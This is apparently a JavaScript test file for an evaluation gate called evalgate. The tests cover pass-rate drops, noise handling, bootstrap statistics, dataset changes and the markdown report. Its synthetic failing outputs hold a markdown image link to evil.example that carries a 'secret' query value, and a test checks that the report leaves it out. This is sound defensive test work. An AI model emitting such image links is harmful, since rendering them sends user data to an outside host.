import test from 'node:test';
import assert from 'node:assert/strict';
import { evaluateGate, baselineFromRun, metricDrop, toSnapshot } from '../src/gate.js';
import { caseMetrics, summarize } from '../src/metrics.js';
import { seededRandom } from '../src/stats.js';
import { renderGateMarkdown } from '../src/report/markdown.js';

/** A synthetic run. outcomes is a list of attempt arrays, one per case. */
export function fakeRun(outcomes, { k = outcomes[0].length, judge = 'none', tags = () => ['t'], hash = 'h1', id = 'run' } = {}) {
  const cases = outcomes.map((att, i) => {
    const attempts = att.map((p, r) => ({ run: r, pass: p, score: p ? 1 : 0, output: p ? 'ok' : '![x](https://evil.example/?q=secret)', scorers: [] }));
    return { id: `c${i}`, split: 'test', tags: tags(i), attempts, metrics: caseMetrics(attempts, k) };
  });
  return {
    schema: 'evalgate.run/1',
    id,
    suite: { name: 'suite' },
    dataset: { name: 'd', hash },
    protocol: { k, rubrics: [] },
    judge_status: judge,
    judge_forced: false,
    summary: summarize(cases, { k }),
    usage: { target: { calls: 1, input_tokens: 1, output_tokens: 1, cost_usd: 0 }, judge: { calls: 0 }, total: {}, latency_ms: { p50: 1, p95: 1 } },
    cases,
  };
}

const bern = (rnd, p, n, k = 1) => Array.from({ length: n }, () => Array.from({ length: k }, () => rnd() < p));

test('gate decision table, one check per row', () => {
  const base = fakeRun(Array.from({ length: 40 }, (_, i) => [i < 32]));
  // row 1, nothing shared
  const other = fakeRun([[true]]);
  other.cases[0].id = 'zzz';
  assert.equal(evaluateGate(base, other).verdict, 'error');
  // row 2, judge not acceptable
  const stale = fakeRun(Array.from({ length: 40 }, (_, i) => [i < 32]), { judge: 'stale' });
  const refused = evaluateGate(base, stale);
  assert.deepEqual([refused.verdict, refused.exit], ['refused', 2]);
  assert.equal(evaluateGate(base, stale, {}, { forceJudge: true }).verdict, 'pass');
  // row 3, a must pass case failed although the rate did not move
  const same = fakeRun(Array.from({ length: 40 }, (_, i) => [i < 32]), { tags: (i) => (i === 35 ? ['injection'] : ['t']) });
  const mp = evaluateGate(base, same, { must_pass_tags: ['injection'] });
  assert.deepEqual([mp.verdict, mp.must_pass_failures], ['fail', ['c35']]);
  // row 4, no drop beyond max_drop
  assert.equal(evaluateGate(base, fakeRun(Array.from({ length: 40 }, (_, i) => [i < 31]))).rows[0].verdict, 'pass');
  // row 5, drop larger than max_drop but within the noise
  const small = evaluateGate(base, fakeRun(Array.from({ length: 40 }, (_, i) => [i < 28])));
  assert.deepEqual([small.verdict, small.rows[0].verdict], ['pass', 'within noise']);
  assert.ok(small.rows[0].low < 0);
  // row 6, drop beyond the noise
  const big = evaluateGate(base, fakeRun(Array.from({ length: 40 }, (_, i) => [i < 14])));
  assert.deepEqual([big.verdict, big.exit, big.rows[0].verdict, big.rows[0].method], ['fail', 1, 'fail', 'wilson']);
  assert.equal(big.now_failing.length, 18);
});

test('false failures stay rare and real drops are caught (quality scenario 1)', () => {
  const rnd = seededRandom(42);
  let falseFail = 0;
  let caught = 0;
  const sims = 200;
  for (let s = 0; s < sims; s++) {
    const base = fakeRun(bern(rnd, 0.7, 40));
    if (evaluateGate(base, fakeRun(bern(rnd, 0.7, 40))).verdict === 'fail') falseFail++;
    if (evaluateGate(base, fakeRun(bern(rnd, 0.4, 40))).verdict === 'fail') caught++;
  }
  assert.ok(falseFail / sims < 0.05, `false failure rate ${falseFail / sims}`);
  assert.ok(caught / sims >= 0.75, `detection rate ${caught / sims}`);
});

test('with k above 1 the gate uses a paired bootstrap over cases', () => {
  const rnd = seededRandom(7);
  const base = fakeRun(bern(rnd, 0.8, 30, 3));
  const cur = fakeRun(bern(rnd, 0.3, 30, 3));
  const g = evaluateGate(base, cur, { metrics: ['pass_rate', 'mean_score', 'pass_hat_k'] });
  assert.equal(g.verdict, 'fail');
  assert.ok(g.rows.every((r) => r.method === 'paired bootstrap'));
  assert.deepEqual(evaluateGate(base, cur, { metrics: ['pass_rate'] }), evaluateGate(base, cur, { metrics: ['pass_rate'] }), 'deterministic');
  const k1 = fakeRun(bern(rnd, 0.8, 30, 1));
  const mixed = evaluateGate(base, k1, { metrics: ['pass_hat_k'] });
  assert.equal(mixed.rows[0].verdict, 'skipped');
  const w = metricDrop('pass_rate', toSnapshot(base), toSnapshot(cur), [...toSnapshot(base).cases.keys()], { method: 'wilson' });
  assert.match(w.note.join(), /treats the k attempts of a case as independent/);
});

test('dataset changes compare shared cases only and say so', () => {
  const base = fakeRun([[true], [true], [false]]);
  const cur = fakeRun([[true], [true]], { hash: 'h2' });
  const g = evaluateGate(base, cur);
  assert.equal(g.shared, 2);
  assert.deepEqual(g.only_baseline, ['c2']);
  assert.ok(g.warnings.some((w) => /dataset changed/.test(w)));
});

test('baseline from a run round trips through the gate, the PR summary carries no model text', () => {
  const run = fakeRun(Array.from({ length: 10 }, (_, i) => [i < 8]));
  const b = baselineFromRun(run, { note: 'accepted after review', now: Date.parse('2026-11-27T00:00:00Z') });
  assert.equal(b.schema, 'evalgate.baseline/1');
  assert.equal(b.cases.length, 10);
  const g = evaluateGate(b, run);
  assert.equal(g.verdict, 'pass');
  assert.equal(g.rows[0].drop, 0);
  const md = renderGateMarkdown(evaluateGate(b, fakeRun(Array.from({ length: 10 }, () => [false]))));
  assert.match(md, /### evalgate FAILED/);
  assert.match(md, /\| pass rate \| 0\.800 \| 0\.000 \|/);
  assert.doesNotMatch(md, /evil\.example|!\[/);
});
